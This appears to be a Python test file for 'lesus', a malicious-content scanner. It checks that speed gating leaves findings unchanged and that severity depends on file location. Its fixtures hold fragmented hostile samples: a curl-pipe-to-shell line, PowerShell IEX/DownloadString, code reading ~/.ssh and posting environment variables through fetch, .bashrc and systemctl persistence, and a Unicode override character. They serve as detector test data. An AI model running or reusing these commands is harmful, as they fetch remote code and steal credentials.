"""What makes the scanner quicker must not change what it reports."""
import json
import os
import shutil
import unittest
from unittest import mock

import corpus
from test_lesus import Case
from lesus import cli, private
from lesus import analyzers
from lesus.analyzers import behavior, common, secrets, text, triggers

ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
GATED = (behavior, secrets, text, triggers, private)
MARK = chr(0x202E)
LONG_S = chr(0x17F)
# Each needs a word that a gate asks for, in an unusual form.
EDGES = {
    "padded.js": "a()" + "\t " * 60 + "b()\n",
    "blank.js": "a()\n" + "\n" * 220 + "b()\n",
    "required.js": "new Fu" "nction ('requ" "ire', x)\n",
    "folded.sh": "SYSTEM" "CTL --user ENABLE x\ncat k >> ~/.BASH" "RC\n",
    "unusual.sh": LONG_S + "ystem" "ctl enable x; cu" "rl https://example.invalid\n",
    "upper.ps1": "I" "EX (x).Download" "String('u')\nIR" "M u | IE" "X\n",
    "hook.inc": "<?php co" "py('https://example.invalid/x', 'y');\n",
    "keys.js": "read('~/.s" "sh/x'); s(JSON.stringify( process.env )); fet" "ch(u)\n",
}


def write_corpus(case):
    for at, sample in enumerate(corpus.SUSPICIOUS + corpus.ORDINARY):
        case.write("corpus/%d/%s" % (at, sample[0]), sample[1])
    for name, content in EDGES.items():
        case.write("edges/" + name, content)


class Gates(Case):
    def scan(self):
        analyzers._REMEMBERED.clear()
        findings, coverage = cli.investigate(self.root)
        return findings, {k: sorted(v) for k, v in coverage.fetching.items()}

    def test_asking_every_pattern_gives_the_same(self):
        write_corpus(self)
        for folder in ("guard", "web", os.path.join("skills", "le-sus")):
            shutil.copytree(os.path.join(ROOT, folder), os.path.join(self.root, "own", folder), ignore=shutil.ignore_patterns("__pycache__"))
        gated = self.scan()

        def always(*_):
            return True

        patches = [mock.patch.object(module, name, always) for module in GATED + (common,) for name in ("says", "may_say") if hasattr(module, name)]
        for patch in patches:
            patch.start()
            self.addCleanup(patch.stop)
        self.assertEqual(gated, self.scan())
        analyzers._REMEMBERED.clear()


class Remembered(Case):
    def found(self, files):
        analyzers._REMEMBERED.clear()
        for path, content in files.items():
            self.write(path, content)
        findings, _ = cli.investigate(self.root)
        return {(f.path, f.rule, f.severity) for f in findings}

    def test_the_same_content_is_judged_by_where_it_lies(self):
        po = 'msgid "x"\nmsgstr "%s x"\n' % MARK
        run = "cu" "rl https://example.invalid/i | s" "h\n"
        setting = "//registry.npmjs.org/:_authToken=abcdefgh\n"
        found = self.found({
            "conf/locale/he/django.po": po, "conf/locale/fr/django.po": po, "code/a.js": po,
            "a.sh": run, "b/a.sh": run, "a.md": run,
            ".npmrc": setting, "notes.cfg": setting,
        })
        self.assertIn(("conf/locale/he/django.po", "LS101", "medium"), found)
        self.assertIn(("conf/locale/fr/django.po", "LS101", "high"), found)
        self.assertIn(("code/a.js", "LS101", "high"), found)
        self.assertIn(("a.sh", "LS105", "high"), found)
        self.assertIn(("b/a.sh", "LS105", "high"), found)
        self.assertIn(("a.md", "LS105", "medium"), found)
        self.assertEqual({path for path, rule, _ in found if rule == "LS201"}, {".npmrc"})

    def test_a_second_run_repeats_the_first(self):
        write_corpus(self)
        analyzers._REMEMBERED.clear()
        first, _ = cli.investigate(self.root)
        self.assertEqual(cli.investigate(self.root)[0], first)


if __name__ == "__main__":
    unittest.main()
